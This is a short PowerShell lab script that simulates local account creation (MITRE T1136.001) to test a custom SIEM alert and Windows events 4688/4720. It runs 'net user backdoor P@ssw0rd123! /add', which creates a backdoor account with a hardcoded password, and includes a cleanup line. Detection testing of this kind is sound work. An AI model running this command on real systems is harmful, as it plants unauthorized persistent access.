# ============================================================
# Attack 9 — Local Account Creation
# MITRE ATT&CK: T1136.001 (Create Account: Local Account)
# Target: win10-victim (192.168.100.81, elevated PowerShell)
#
# Custom Alert: Rule 100105 (Level 10 — Event 4688 / if_sid 67027)
# Native Telemetry: Windows Security Event ID 4688 & 4720
# ============================================================
# WARNING: Run ONLY in an isolated lab environment you own.
# ============================================================

Get-Date -Format "yyyy-MM-dd HH:mm:ss zzz"

# Create local backdoor test account
net user backdoor P@ssw0rd123! /add

# Verify account creation
net user backdoor

# Cleanup after testing:
# net user backdoor /delete
